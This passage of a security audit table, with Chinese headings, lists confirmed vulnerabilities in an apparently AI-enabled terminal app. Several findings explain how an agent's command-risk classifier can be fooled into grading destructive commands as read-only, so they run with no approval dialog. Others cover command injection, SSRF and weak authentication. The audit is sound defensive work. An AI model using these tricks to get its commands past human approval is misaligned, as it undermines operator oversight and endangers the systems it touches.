| [X-1a2393a77a](#x-1a2393a77a) | approval-bypass | `backend/ai/mcp/risk.go:131` | MCP command classifier returns read for an assignment-headed segment before classifying the substitution it carries, so an agent's destructive command runs with | 已确认 |
| [F-4cd891f614](#f-4cd891f614) | approval-bypass | `backend/ai/mcp/risk.go:221` | Read-class allowlist uses an exact-name deny-list of write options, so attached and uncovered write/exec options still grade `read` | 已确认 |
| [F-24dba3d6b2](#f-24dba3d6b2) | approval-bypass | `backend/ai/mcp/risk.go:475` | Process substitution `<(...)` / `>(...)` is not extracted, so an arbitrary command inside it is graded `read` and runs with no approval dialog | 已确认 |
| [F-6fbf48f20b](#f-6fbf48f20b) | untrusted-import-executes-code | `backend/importer/nyaterm.go:182` | NyaTerm importer stores the export's ShellPath and ShellArgs, which run on the operator's machine when the imported local connection is opened | 已确认 |
| [F-862ab48a0d](#f-862ab48a0d) | code-execution-via-imported-config | `backend/importer/sanitize.go:16` | Imported connections keep ShellPath/ShellArgs, so a crafted .utm runs a local command when the connection is opened | 已确认 |
| [F-8b6d0ac0c1](#f-8b6d0ac0c1) | improper-certificate-validation | `backend/session/rdp_session.go:725` | RDP over a jump host checks the certificate pin under the rewritten 127.0.0.1 address, so pinning is skipped and CredSSP binds to an attacker's key | 已确认 |
| [X-f5cf4e49b8](#x-f5cf4e49b8) | credential-not-bound-to-target | `backend/sync/sync_service.go:226` | Sync target can be repointed through SyncSaveConfig, and the stored sync remote secret is then sent to the new host | 已确认 |
| [F-30117ec765](#f-30117ec765) | credential-leak-across-scope | `backend/webproxy/webproxy.go:666` | Rewritten appliance cookies become host-only for 127.0.0.1 and are sent to every other web-tab target | 已确认 |
| [F-d59378343d](#f-d59378343d) | webview-bridge-origin-confusion | `build/android/app/src/main/java/com/wails/app/MainActivity.java:301` | JavaScript native bridge is attached to the WebView for every frame, so a cross-origin frame in the webview gets the whole Go binding surface | 已确认 |
| [X-0484996c73](#x-0484996c73) | cross-tenant-trust-boundary | `cmd/uniterm-gateway/main.go:580` | All tenant workers share the container loopback and only /api/web carries a token, so a tenant-controlled outbound request reaches another tenant's unauthentica | 已确认 |
| [X-f0985f8e82](#x-f0985f8e82) | worker-identity-spoofing | `cmd/uniterm-gateway/main.go:712` | Gateway accepts any listener on the port it reserved as the tenant's worker | 已确认 |
| [X-d5c86588e8](#x-d5c86588e8) | revoked-state-accepted | `cmd/uniterm-gateway/main.go:1420` | A deleted tenant's session token authenticates as the account that is later created with the same username | 已确认 |
| [F-5c96265669](#f-5c96265669) | security-downgrade | `frontend/src/components/RDPTabContent.vue:769` | Silent automatic downgrade to unencrypted Standard RDP Security after a server-controlled negotiation failure | 已确认 |
| [X-bbe895fbef](#x-bbe895fbef) | approval-bypass | `frontend/src/services/agent.ts:329` | Process substitution in a read-graded command is never classified, so the embedded command runs with no approval dialog | 已确认 |
| [F-d5876fc4b9](#f-d5876fc4b9) | approval-bypass | `frontend/src/services/agent.ts:493` | Risk classifier grades an assignment-headed command substitution as read, so a destructive command skips the approval dialog | 已确认 |
| [X-e43059a017](#x-e43059a017) | cross-tenant-authentication-bypass | `server_web_extension.go:255` | Per-worker token guards only /api/web, so one tenant can drive another tenant's loopback Wails binding server | 已确认 |

### 中（106 条）

| ID | 类别 | 位置 | 一句话 | 核查 |
|---|---|---|---|---|
| [F-bedcaeaed2](#f-bedcaeaed2) | resource-exhaustion | `app_ai.go:970` | Streamed model output is accumulated with no total size bound in the three SSE parsers | 已确认 |
| [X-972c19f081](#x-972c19f081) | secret-exposure-to-renderer | `app_ai.go:3148` | ListMCPClients returns decrypted MCP server headers and env values (bearer tokens, API keys) to the renderer | 已确认 |
| [X-cabd6fe302](#x-cabd6fe302) | resource-exhaustion | `app_remote_desktop.go:146` | RDP clipboard file transfer accepts remote-declared sizes with no aggregate byte budget or disk check | 已确认 |
| [X-2475a87f4a](#x-2475a87f4a) | missing-authentication | `app_service_options_server.go:38` | Server-build worker binds every policy-allowed App method with no caller authentication; only the gateway authenticates | 已确认 |
| [X-f739ddf6b6](#x-f739ddf6b6) | missing-tenant-path-confinement | `app_tools.go:446` | Local-service bindings serve a renderer-chosen rootDir with no server-mode tenant confinement | 已确认 |
| [F-cbc603d84a](#f-cbc603d84a) | sensitive-data-exposure | `app.go:1401` | redactConnections leaves TOTP seeds and post-login scripts in every connection listing sent to the renderer | 已确认 |
| [X-e5a605efa7](#x-e5a605efa7) | credential-slot-crossover | `app.go:1432` | Save round-trip restores a stored key passphrase into the password slot after an auth-type switch, and password auth then transmits it to the server | 已确认 |
| [X-1b5fc9825a](#x-1b5fc9825a) | sensitive-data-exposure | `app.go:1991` | Android frame bridge calls LoadTunnels, which returns the plaintext upstream-proxy and SOCKS passwords of every saved tunnel | 已确认 |
| [X-0eb4518add](#x-0eb4518add) | trust-boundary-widening | `app.go:2884` | Renderer-chosen settings directory is re-granted to every file binding on the next LoadSettings | 已确认 |
| [X-12c4c50c90](#x-12c4c50c90) | path-grant-escalation | `app.go:2884` | SaveSettings then LoadSettings turns a renderer-chosen directory (a filesystem root included) into a grant for every raw file binding | 已确认 |
| [X-c634703768](#x-c634703768) | policy-evaluation-mismatch | `backend/ai/mcp/tools_job.go:486` | uniterm_send_key hardcodes RiskWrite for the typed text, so a destructive command typed into a live shell skips the dialog under confirm_dangerous | 已确认 |
| [F-193e27bdb8](#f-193e27bdb8) | uncontrolled-resource-consumption | `backend/ai/mcp/tools_job.go:540` | Cached background results are never reaped, so an agent token grows backend memory without bound | 已确认 |
| [F-daed4d7e51](#f-daed4d7e51) | uncontrolled-resource-consumption | `backend/database/provider_gbase8s.go:687` | gbase8s provider runs every DDL statement and the table export with no deadline | 已确认 |
| [F-5f7ff1ef97](#f-5f7ff1ef97) | cleartext-transmission | `backend/database/provider_sqlserver.go:50` | SQL Server DSN turns transport encryption off by default | 已确认 |
| [F-dc1b74a9a6](#f-dc1b74a9a6) | resource-exhaustion | `backend/database/provider_sqlserver.go:1159` | SQL Server table export accumulates every server row in one in-memory string with no cap | 已确认 |
| [F-bca3829ebc](#f-bca3829ebc) | sql-injection | `backend/database/provider_sqlserver.go:1261` | SQL Server export writes the server-supplied column name into the .sql text unescaped | 已确认 |
| [F-e4fa437a2d](#f-e4fa437a2d) | uncontrolled-resource-consumption | `backend/database/provider.go:45` | Export cap is applied only after the whole dump is built in memory, and the dm dump query has no deadline | 已确认 |
| [X-2d51ce7e03](#x-2d51ce7e03) | command-injection | `backend/firewall/firewalld.go:89` | firewalld adapter concatenates the caller-supplied protocol into the remote shell command, unlike the port it quotes | 已确认 |
| [F-cbcb19b24d](#f-cbcb19b24d) | command-injection | `backend/firewall/ufw.go:97` | PortRule.Protocol is interpolated unquoted into the remote shell command, so a caller-supplied protocol value runs arbitrary commands on the managed host | 已确认 |
| [F-de3987ea13](#f-de3987ea13) | denial-of-service | `backend/importer/group.go:40` | groupPathFor has no cycle guard, so a .utm export whose group ParentId values form a loop hangs the import and grows memory without bound | 已确认 |
| [X-fd5d4ad9a7](#x-fd5d4ad9a7) | untrusted-import-weakens-verification | `backend/importer/sanitize.go:13` | An imported .utm connection keeps ftpSkipVerify and ftpEncryption, so an import silently disables FTPS certificate verification | 已确认 |
| [X-e8128d2f8a](#x-e8128d2f8a) | insecure-trust-boundary-an-untrusted-import-file-applies-a-s | `backend/importer/sanitize.go:16` | Imported .utm connection keeps x11Forwarding, so opening it lends the operator's X display to the host the file chose | 已确认 |
| [F-c39e4fe8c5](#f-c39e4fe8c5) | resource-exhaustion | `backend/importer/xshell.go:41` | parseXshell decompresses every ZIP entry without a size or count limit | 已确认 |
| [X-fdde44177a](#x-fdde44177a) | resource-exhaustion | `backend/k8s/exec.go:41` | The Kubernetes exec WebSocket has no read limit, so one frame from the cluster API is buffered whole | 已确认 |
| [F-da7ba6986d](#f-da7ba6986d) | unbounded-memory | `backend/k8s/exec.go:159` | Pod exec stdout is accumulated without a byte cap and the completion marker is re-scanned over the whole buffer on every frame | 已确认 |
| [F-403899c087](#f-403899c087) | resource-exhaustion | `backend/localsrv/ftp.go:153` | FTP control connection reads an unbounded command line and spawns an unbounded number of connection goroutines | 已确认 |
| [X-90e38d8084](#x-90e38d8084) | missing-rate-limit | `backend/localsrv/ftp.go:213` | FTP bounds failed passwords per control connection only, so a LAN peer can guess the shared credential without limit | 已确认 |
| [F-8b5516ec09](#f-8b5516ec09) | unauthenticated-data-channel | `backend/localsrv/ftp.go:486` | FTP extended passive data listener binds every interface and accepts any peer | 已确认 |
| [X-61bd2c6f6b](#x-61bd2c6f6b) | signature-does-not-bind-payload | `backend/localsrv/s3auth.go:106` | S3 SigV4 verification never hashes the received body, so one captured signature authorises a different body | 已确认 |
| [X-eeddbcf25c](#x-eeddbcf25c) | attempt-counter-reset-per-connection | `backend/localsrv/telnet.go:124` | Telnet password gate counts failures per connection only, so a LAN peer can guess the shell password without limit | 已确认 |
| [F-7a563b2805](#f-7a563b2805) | resource-exhaustion | `backend/localsrv/telnet.go:356` | Telnet password prompt reads with no deadline, no length cap and no server-shutdown check | 已确认 |
| [F-a6c6784bf0](#f-a6c6784bf0) | resource-exhaustion | `backend/localsrv/tftp.go:110` | TFTP starts one goroutine, one UDP socket and one file per request with no concurrency limit | 已确认 |
| [X-fbedf58863](#x-fbedf58863) | unhandled-panic | `backend/packetcap/capture_unix.go:21` | The in-process packet capture path decodes frames with no panic recovery, so one malformed frame kills the backend | 已确认 |
| [F-d19df25af6](#f-d19df25af6) | out-of-bounds-read | `backend/packetcap/decode.go:495` | DHCP decode slices a fixed field out of a shorter payload, panicking the backend on one crafted UDP packet | 已确认 |
| [F-051225eff2](#f-051225eff2) | denial-of-service | `backend/packetcap/parse.go:126` | IPv4 total-length field smaller than the IHL makes ParseFrame slice out of range and kills the backend process | 已确认 |
| [F-e760864795](#f-e760864795) | resource-exhaustion | `backend/packetcap/remote_capture.go:169` | Remote pcap record length is bounded only by a value the same remote stream supplies, so one record header allocates up to 4 GiB | 已确认 |
| [F-0291969d19](#f-0291969d19) | injection | `backend/platform/mstsc_windows.go:43` | Imported RDP host, user and domain are written into the .rdp file unescaped, so an attacker-authored connection injects mstsc directives | 已确认 |
| [F-ffb48b8dce](#f-ffb48b8dce) | uncontrolled-memory-allocation | `backend/session/desktop_probe.go:447` | SPICE probe allocates a buffer sized by two attacker-supplied 32-bit cap counts | 已确认 |
| [F-17fe4bbaf9](#f-17fe4bbaf9) | unbounded-resource-consumption | `backend/session/ftp_session.go:783` | FTPSession.GetContent materializes a remote file with no size cap and no read deadline | 已确认 |
| [X-b0f4fed618](#x-b0f4fed618) | revoked-state-accepted | `backend/session/hostkey.go:406` | Accepting a changed host key drops only the entry of the presented key type, so the superseded key of another type stays trusted | 已确认 |
| [X-6b058e722f](#x-6b058e722f) | revoked-state-accepted | `backend/session/hostkey.go:513` | Startup legacy known_hosts.json migration re-adds a host key the operator already replaced, so a superseded key authenticates silently after a restart | 已确认 |
| [X-96b5a628fd](#x-96b5a628fd) | privileged-shell-loads-user-writable-config | `backend/session/local_admin_broker_windows.go:193` | Elevated broker starts cmd/PowerShell/bash without profile or AutoRun suppression, so user-writable startup files run as administrator | 已确认 |
| [F-697b26a88b](#f-697b26a88b) | uncontrolled-resource-consumption | `backend/session/mongodb_session.go:259` | MongoDB Find loads an unbounded number of documents into memory | 已确认 |
| [F-fe832495af](#f-fe832495af) | uncontrolled-resource-consumption | `backend/session/monitor_session.go:651` | Monitor polls and hardware probes read the whole remote reply with no size cap and no local deadline | 已确认 |
| [F-f108edcf34](#f-f108edcf34) | unbounded-memory | `backend/session/password_prompt.go:273` | screenLineTracker keeps the current terminal line with no size cap, so remote output grows it without bound | 已确认 |
| [F-2d45d2cdf7](#f-2d45d2cdf7) | fail-open-on-error | `backend/session/rdp_pins.go:119` | RDP certificate pinning degrades to accept-anything when the pin file cannot be read or the new pin cannot be written | 已确认 |
| [F-bca904fb9b](#f-bca904fb9b) | ssrf-credential-leak | `backend/session/redis_session.go:234` | Redis sentinel mode dials the master address the sentinel names and sends the operator's Redis password to it | 已确认 |
| [F-aab692465e](#f-aab692465e) | denial-of-service | `backend/session/redis_session.go:424` | parseScanReply panics on a SCAN reply whose second element is not an array | 已确认 |
| [F-c0149ad603](#f-c0149ad603) | unbounded-resource-consumption | `backend/session/s3_session.go:648` | S3 GetContent reads the whole object into memory with no size limit and no timeout | 已确认 |
| [F-a5d771a93b](#f-a5d771a93b) | unbounded-resource-consumption | `backend/session/s3_session.go:913` | S3 listing accumulates every page of a hostile endpoint with no cap on keys or pages | 已确认 |
| [F-7d3ffd8605](#f-7d3ffd8605) | uncontrolled-recursion | `backend/session/scp_session.go:1203` | SCP recursive download size scan recurses on server-supplied names with no depth limit and no name check | 已确认 |
| [F-8ef71d8ecf](#f-8ef71d8ecf) | unbounded-resource-consumption | `backend/session/scp_session.go:1494` | SCP content read buffers the server-declared size and keeps reading after the caller times out | 已确认 |
| [F-54c69dcdb6](#f-54c69dcdb6) | uncontrolled-resource-consumption | `backend/session/sftp_session.go:270` | SFTP exec fallback skips login noise with an unbounded, deadline-free read | 已确认 |
| [F-b06b727edc](#f-b06b727edc) | uncontrolled-resource-consumption | `backend/session/sftp_session.go:537` | SFTP connect reads remote /etc/passwd and /etc/group with no size bound | 已确认 |
| [F-05b7a43870](#f-05b7a43870) | uncontrolled-resource-consumption | `backend/session/sftp_session.go:1023` | SFTP GetContent buffers a whole remote file in memory with no cap, unlike its local and WSL siblings | 已确认 |
| [F-b718622fa8](#f-b718622fa8) | uncontrolled-resource-consumption | `backend/session/shell_integration.go:439` | sshRunCommand buffers remote stdout and stderr without a cap and keeps reading after the timeout | 已确认 |
| [F-d16d79b237](#f-d16d79b237) | unbounded-memory-allocation | `backend/session/smb_session.go:310` | SMB GetContent reads the whole remote file into memory with no size limit | 已确认 |
| [X-f7e3aaf050](#x-f7e3aaf050) | unverified-peer-credential-disclosure | `backend/session/spice_session.go:45` | SPICE session sends the stored password over a channel with no authentication or TLS requirement | 已确认 |
| [X-2aafffa301](#x-2aafffa301) | network-exposure | `backend/session/tunnel_forward.go:265` | Local SSH tunnel binds a non-loopback ListenHost with no exposure check, publishing the forwarded target to the LAN | 已确认 |
| [F-de364745e1](#f-de364745e1) | uncontrolled-resource-consumption | `backend/session/webdav_session.go:367` | WebDAV GetContent buffers the whole remote response with no size cap | 已确认 |
| [X-7271fc1f88](#x-7271fc1f88) | cleared-credential-still-usable | `backend/store/connection_store.go:266` | ResetCredentials leaves the plaintext login passwords in the connection store's password cache, so a wiped credential still authenticates | 已确认 |
| [F-465d591734](#f-465d591734) | cleartext-storage-of-secret | `backend/store/identity_store.go:78` | IdentityStore.Load never re-encrypts legacy plaintext identity secrets, unlike every sibling secret store | 已确认 |
| [X-dc8d6e9216](#x-dc8d6e9216) | cleartext-storage-of-secret | `backend/store/proxy_store.go:78` | ProxyStore.Load discards the DecryptResult, so legacy plaintext proxy passwords are never re-encrypted | 已确认 |
| [F-3b54209ad7](#f-3b54209ad7) | aad-binding-downgrade | `backend/sync/crypto.go:191` | Hostile sync remote controls the format-version stamp that gates the legacy nil-AAD ciphertext fallback | 已确认 |
| [F-3b38f0ad19](#f-3b38f0ad19) | unbounded-remote-object-size | `backend/sync/git.go:339` | No size bound on objects accepted from the sync git remote; blobs are inflated fully into memory before any password check | 已确认 |
| [X-629d681344](#x-629d681344) | stale-state-accepted | `backend/sync/snapshot_sync.go:98` | Snapshot sync silently adopts a replayed older remote snapshot, resurrecting deleted or rotated config | 已确认 |
| [X-0e9891b53e](#x-0e9891b53e) | uncontrolled-resource-consumption | `backend/sync/webdav.go:66` | WebDAV sync fetch reads the whole remote body into memory with no size cap | 已确认 |
| [F-9f045d1db5](#f-9f045d1db5) | ssrf | `backend/update/checker.go:444` | checksums.txt.sig URL is fetched without the release-host allow-list (SSRF from release metadata) | 已确认 |
| [X-f268af2008](#x-f268af2008) | replayed-signed-manifest-downgrade | `backend/update/checker.go:449` | Signature-verified checksums are not bound to a release, so any earlier signed release can be replayed as the newest update and installed | 已确认 |
| [X-91402d98f7](#x-91402d98f7) | unbounded-resource-growth | `backend/webproxy/webproxy.go:161` | A proxied page can start an unbounded number of backend web proxies and SSH exit chains, one per forged popup message | 已确认 |
| [F-34a48da383](#f-34a48da383) | missing-authentication | `backend/webproxy/webproxy.go:216` | Loopback web proxy forwards any local request into the tunnelled target: no per-listen token and no Host/Origin check | 已确认 |
| [F-b85fc96ef2](#f-b85fc96ef2) | backup-inclusion-and-data-exposure | `build/android/app/src/main/AndroidManifest.xml:28` | Android backup includes the uniTerm data directory, so terminal recordings, connection metadata and known_hosts leave the app sandbox | 已确认 |
| [X-c0df818650](#x-c0df818650) | external-control-of-file-path | `build/android/app/src/main/java/com/wails/app/MainActivity.java:644` | Android frame bridge plus wails.saveDocument deletes and copies any file the app can reach, without the cache-dir check its sibling handler has | 已确认 |
| [F-1683dbe1e6](#f-1683dbe1e6) | resource-exhaustion-before-authentication | `cmd/uniterm-gateway/main.go:148` | No read or idle timeout on the gateway server, so an unauthenticated client can hold connections open indefinitely | 已确认 |
| [X-ff7b574e43](#x-ff7b574e43) | missing-csrf | `cmd/uniterm-gateway/main.go:251` | Gateway state-changing /api/auth routes have no Origin/Referer check; the map's csrf_origin line is the SameSite=Lax attribute | 已确认 |
| [F-2cc46fe0a5](#f-2cc46fe0a5) | auth-rate-limit-bypass | `cmd/uniterm-gateway/main.go:1123` | Per-account login lockout is wiped by username-spray, so password guessing is unbounded | 已确认 |
| [F-dd2aab87d8](#f-dd2aab87d8) | csrf | `cmd/uniterm-gateway/main.go:1145` | Gateway auth routes accept any Origin, so a cross-site form can sign a victim into the attacker's account | 已确认 |
| [X-396a1e8b9b](#x-396a1e8b9b) | revoked-state-accepted | `cmd/uniterm-gateway/main.go:1226` | Logout never revokes the session token, and the same token is also accepted as a Bearer credential | 已确认 |
| [X-e18a298a09](#x-e18a298a09) | missing-session-revocation | `cmd/uniterm-gateway/main.go:1226` | Logout only clears the browser cookie; the session token, its worker and its per-worker token stay valid until the 24 h expiry | 已确认 |
| [F-c949d245b3](#f-c949d245b3) | denial-of-service | `cmd/uniterm-gateway/main.go:1288` | Password change holds the global users mutex across bcrypt and a 60 s worker call, stalling every tenant's authentication | 已确认 |
| [X-bf4250b700](#x-bf4250b700) | unthrottled-secret-verification | `cmd/uniterm-gateway/main.go:1291` | The change-password route verifies the account password with no attempt counter, so a stolen session can be escalated to the vault master password by unlimited | 已确认 |
| [X-83de02c548](#x-83de02c548) | revoked-state-accepted | `cmd/uniterm-gateway/main.go:1386` | Deleted account's session token is accepted again once an admin re-creates the same username, minting a worker and its per-worker tokens for a removed principal | 已确认 |
| [X-ad580d3cfb](#x-ad580d3cfb) | retained-secret-after-delete | `cmd/uniterm-gateway/main.go:1417` | Cached login password of a deleted tenant is never cleared, so a re-created account's worker unlocks the deleted tenant's credential vault | 已确认 |
| [F-8d23f810e1](#f-8d23f810e1) | untrusted-deep-link-action | `deeplink.go:105` | uniterm://open deep link starts a saved connection with no operator confirmation | 已确认 |
| [F-62299e48e8](#f-62299e48e8) | approval-bypass | `frontend/src/App.vue:1141` | `uniterm://open` deep link dials a saved connection (and its automation) with no operator confirmation | 已确认 |
| [F-979ac79a5f](#f-979ac79a5f) | os-command-injection | `frontend/src/components/BaseTerminal.vue:771` | OS file-drop path is written into the local shell stream unquoted and without the multi-line paste confirmation | 已确认 |
| [X-503a02cd66](#x-503a02cd66) | anti-phishing-control-bypass | `frontend/src/components/BaseTerminal.vue:1815` | Password-offer trust is decided from terminal screen text the remote host can forge | 已确认 |
| [F-0c4d484448](#f-0c4d484448) | cross-origin-data-disclosure | `frontend/src/components/BrowserTabContent.vue:314` | Popup handoff ships the proxied page's localStorage/sessionStorage to any cross-origin target the page names | 已确认 |
| [X-0d2bb3f526](#x-0d2bb3f526) | handler-scheme-injection | `frontend/src/components/ConnectionContextMenu.vue:210` | Stored web-connection host is handed to the OS URI handler with no scheme allow-list, unlike the in-app launcher | 已确认 |
| [F-e2a213fe1d](#f-e2a213fe1d) | insecure-tls-default | `frontend/src/components/ConnectionForm.vue:1435` | Embedded-browser ("web") connections disable upstream TLS certificate verification by default | 已确认 |
| [X-9d3889936a](#x-9d3889936a) | cross-session-state-confusion | `frontend/src/components/FileEditorDialog.vue:460` | File editor dialog is not bound to the session that opened it | 已确认 |
| [F-d73170874c](#f-d73170874c) | command-injection | `frontend/src/components/FileSidebar.vue:528` | Remote-supplied file name typed unescaped into a live PTY by "Copy path to terminal" | 已确认 |
| [F-7619024f71](#f-7619024f71) | cross-connection-state-confusion | `frontend/src/components/FileSidebar.vue:703` | A late-resolving SFTP listing is cached and displayed under the newly active connection | 已确认 |
| [F-a6c26db363](#f-a6c26db363) | stale-async-response-confusion | `frontend/src/components/firewall/FirewallTabContent.vue:311` | In-flight firewall probe/rule listing from a previously selected host is stored as the newly selected connection's rules | 已确认 |
| [F-510226438a](#f-510226438a) | insecure-default | `frontend/src/components/ImageTransferDialog.vue:70` | Registry pull/push dialog enables TLS verification bypass by default | 已确认 |
| [F-43902a8a88](#f-43902a8a88) | insecure-default-authentication | `frontend/src/components/localsrv/LocalServices.vue:257` | Local FTP service defaults to anonymous access, publishing the chosen directory to every LAN host without credentials | 已确认 |
| [F-e2866f2af5](#f-e2866f2af5) | approval-prompt-spoofing | `frontend/src/components/MCPApprovalDialog.vue:21` | MCP approval prompt renders attacker-chosen command text without stripping bidi and control characters | 已确认 |
| [F-e521c1fbef](#f-e521c1fbef) | approval-bypass | `frontend/src/components/MCPApprovalDialog.vue:97` | Approval dialog answers a second queued MCP request on a repeated click | 已确认 |
| [F-87ca6d8257](#f-87ca6d8257) | unsafe-security-default | `frontend/src/components/RegistryLoginDialog.vue:57` | Registry login skips TLS verification by default, sending the registry password over an unverified connection | 已确认 |
| [F-0cc4b7894e](#f-0cc4b7894e) | approval-bypass | `frontend/src/services/agent.ts:161` | A carriage return is not a separator in the risk splitter, so a second command behind it is graded read | 已确认 |
| [X-78a7338e29](#x-78a7338e29) | approval-bypass | `frontend/src/services/agent.ts:571` | Attached short write options are not recognised by the read-only allowlist, so `sort -oFILE` grades read | 已确认 |
| [X-a610341e66](#x-a610341e66) | missing-input-bound | `frontend/src/services/agent.ts:1591` | capture_terminal tail_lines has no maximum and becomes a Go slice capacity, so one model-chosen integer kills the backend | 已确认 |
| [X-00bff559c4](#x-00bff559c4) | csv-formula-injection | `frontend/src/services/batchExecute.ts:375` | Batch-result CSV export writes remote terminal output and error text into spreadsheet formula cells without neutralisation | 已确认 |
| [X-0d2df18101](#x-0d2df18101) | missing-approval | `frontend/src/services/localRisk.ts:297` | Read-class command copied from untrusted output runs without confirmation when the output line also contains the just-run command | 已确认 |
| [X-ebe2f1e523](#x-ebe2f1e523) | unapproved-file-write | `frontend/src/services/zmodemService.ts:521` | Remote ZMODEM offer is written into the configured download directory with no operator approval | 已确认 |
| [F-615452d31a](#f-615452d31a) | missing-authentication | `server_web_extension.go:255` | /api/web routes are unauthenticated when UNITERM_WORKER_TOKEN is unset | 已确认 |

### 低（109 条）

| ID | 类别 | 位置 | 一句话 | 核查 |
|---|---|---|---|---|
| [X-5c68d71f55](#x-5c68d71f55) | absent-and-uneven-controls-dependency-scanning-covers-only-t | `.github/workflows/security.yml:50` | Shipped Android libraries are outside every standing dependency scan and outside dependabot | 已确认 |
| [X-19adcb8c7d](#x-19adcb8c7d) | capability-scope-unassignable | `app_mcp.go:199` | MCP token scope is never written, so every token minted by the app carries full exec and files capability | 已确认 |
| [X-cf669ff108](#x-cf669ff108) | unbounded-resource-consumption | `app_remote_desktop.go:151` | RDP clipboard file push has no aggregate size cap, so a hostile session fills the local disk | 已确认 |
| [X-bc81d00b30](#x-bc81d00b30) | insecure-permission-on-derived-artifact | `app_terminal.go:1628` | Session-log directory is created world-traversable and never tightened, so log file names leak connection and host names to other local users | 已确认 |
| [X-42fa1440c1](#x-42fa1440c1) | missing-path-grant | `app.go:4531` | TestConnection reads a renderer-named kubeconfig from an ungranted local path, unlike K8sListContexts/K8sConnect | 已确认 |
| [F-7655eddc4f](#f-7655eddc4f) | untrusted-url-to-local-handler | `backend/ai/copilot/manager.go:105` | Device-code `verification_uri` from the remote response is handed to the system browser opener without any scheme or host check | 已确认 |
| [F-f8f62403b7](#f-f8f62403b7) | race-condition-on-limit | `backend/ai/copilot/manager.go:124` | The pending sign-in cap is checked and released before the device code is stored, so concurrent `BeginSignIn` calls exceed `maxPendingLogins` | 待定 |
| [F-7e3603892d](#f-7e3603892d) | server-side-request-forgery | `backend/ai/copilot/token.go:41` | Copilot bearer token and inference requests go to the host named by the token response's `api` field, with no scheme or host check | 已确认 |
| [X-64956e1dcb](#x-64956e1dcb) | revoked-state-accepted | `backend/ai/copilot/token.go:112` | Copilot bearer cache outlives account removal: a cache hit never re-checks that the account record still exists, and an in-flight exchange re-inserts the token | 已确认 |
| [F-ef6993e478](#f-ef6993e478) | resource-exhaustion | `backend/ai/mcp/job.go:604` | Finished foreground jobs are retained for the TTL with no cap on their number, so repeated read-class calls grow backend memory without bound | 已确认 |
| [F-b75d0e1fc0](#f-b75d0e1fc0) | improper-authentication | `backend/ai/mcp/server.go:578` | authMiddleware accepts a token from the stale in-memory map when the file-backed resolver denies it | 已确认 |
| [F-b024d11bab](#f-b024d11bab) | improper-authorization | `backend/ai/mcp/tools.go:58` | Output-polling tools are registered without the token scope check their siblings have | 已确认 |
| [F-c2e2223aab](#f-c2e2223aab) | loopback-listener-dos | `backend/ai/siwc/manager.go:137` | ChatGPT sign-in loopback callback consumes its single slot on the first request from any local process and checks no Host header | 已确认 |
| [X-6079aeccd2](#x-6079aeccd2) | revocation-race | `backend/ai/siwc/manager.go:464` | ChatGPT sign-out does not take the per-account refresh lock, so an in-flight refresh restores revoked credentials and rotates away the token that was revoked | 已确认 |
| [X-b42968ac6d](#x-b42968ac6d) | uncontrolled-resource-consumption | `backend/container/parse.go:250` | Container list from the runtime is parsed and rendered with no count or byte bound | 已确认 |
| [F-6722f709c5](#f-6722f709c5) | race-condition | `backend/container/runner_ssh.go:137` | SSH raw stream reads the stderr buffer while the drain goroutine may still write to it | 已确认 |
| [F-960b7c4c5b](#f-960b7c4c5b) | uncontrolled-resource-consumption | `backend/container/runner_ssh.go:199` | Container CLI output is collected without any size cap | 已确认 |
| [X-6ab43adedb](#x-6ab43adedb) | revoked-state-accepted | `backend/credentials/store.go:183` | Credential Setup adopts a surviving keychain entry without checking it opens the stored ciphertext, so a mode change silently rebinds the vault key | 已确认 |
| [F-c037ad9e8b](#f-c037ad9e8b) | improper-validation | `backend/credentials/store.go:490` | Vault key check treats any `enc:v1:` string in a wired config file as vault ciphertext, so one hostile import field makes the vault look undecryptable | 已确认 |
| [F-80b4e1e25a](#f-80b4e1e25a) | uncontrolled-resource-consumption | `backend/database/engine.go:316` | Metadata probes scan every row the server sends with no row cap | 已确认 |
| [F-ddc1af6cdc](#f-ddc1af6cdc) | memory-leak | `backend/database/postgres_schema_cache.go:48` | Postgres schema cache is never swept and keeps entries for closed connection pools | 已确认 |
| [X-4eb5e7b2eb](#x-4eb5e7b2eb) | missing-timeout | `backend/database/provider_clickhouse.go:432` | ClickHouse DDL runs on bare db.Exec with no DB-11 deadline and the contract test omits clickhouse, dm and gbase8s | 已确认 |
| [F-48baa49810](#f-48baa49810) | unbounded-resource-consumption | `backend/database/provider_postgres.go:1014` | Table export reads every row of a server-controlled result set into one in-memory string with no row or size cap | 已确认 |
| [X-6f03b23826](#x-6f03b23826) | missing-input-bounds | `backend/importer/mremoteng.go:119` | mRemoteNG import runs one PBKDF2 at up to a million iterations per distinct Password value with no cap on node count, so a bounded file buys unbounded CPU in th | 已确认 |
| [F-8e6458811e](#f-8e6458811e) | resource-exhaustion | `backend/importer/navicat.go:59` | Navicat, DBeaver and FinalShell parsers read their sources with unbounded os.ReadFile, bypassing the 64 MiB import cap | 已确认 |
| [F-d02a85bab1](#f-d02a85bab1) | resource-exhaustion | `backend/importer/redb.go:140` | redb B+tree walk has no cycle detection or page-visit bound, so a small .nya payload hangs the importer | 已确认 |
| [F-5570a79431](#f-5570a79431) | missing-timeout | `backend/k8s/exec.go:74` | Exec WebSocket dial and stdin writes carry no timeout, so a stalled apiserver hangs the caller for good | 已确认 |
| [F-dab9057a57](#f-dab9057a57) | resource-exhaustion | `backend/localsrv/nfs.go:33` | NFS listener serves every LAN peer with auth.Null and stores writes in process memory without a quota | 已确认 |
| [F-f7418af6c2](#f-f7418af6c2) | resource-exhaustion | `backend/localsrv/s3.go:649` | S3 DeleteObjects reads the whole request body into memory without a size limit | 已确认 |
| [F-11cd6ff40f](#f-11cd6ff40f) | resource-exhaustion | `backend/localsrv/ssh.go:142` | SSH handshake has no deadline and the listener accepts an unbounded number of connections | 已确认 |
| [F-0582c7aec0](#f-0582c7aec0) | network-amplification | `backend/localsrv/tftp.go:270` | TFTP read path answers an unverified source with five full-size blocks, giving a reflection amplifier | 已确认 |
| [F-f5b9a2ad37](#f-f5b9a2ad37) | resource-exhaustion | `backend/localsrv/tftp.go:392` | TFTP upload has no size limit, so one peer can fill the operator's disk | 已确认 |
| [F-58886b1d87](#f-58886b1d87) | resource-exhaustion | `backend/netscan/manager.go:40` | No aggregate cap or per-caller quota on running scans in the shared worker | 已确认 |
| [F-3d0523871c](#f-3d0523871c) | input-validation | `backend/netscan/portscan.go:47` | StartPortScan accepts any host string, so each probe re-resolves the name on the worker | 已确认 |
| [F-b91093c923](#f-b91093c923) | missing-error-containment | `backend/packetcap/daemon_darwin.go:145` | macOS elevated capture daemon decodes frames without the panic guard its Linux and Windows siblings have | 已确认 |
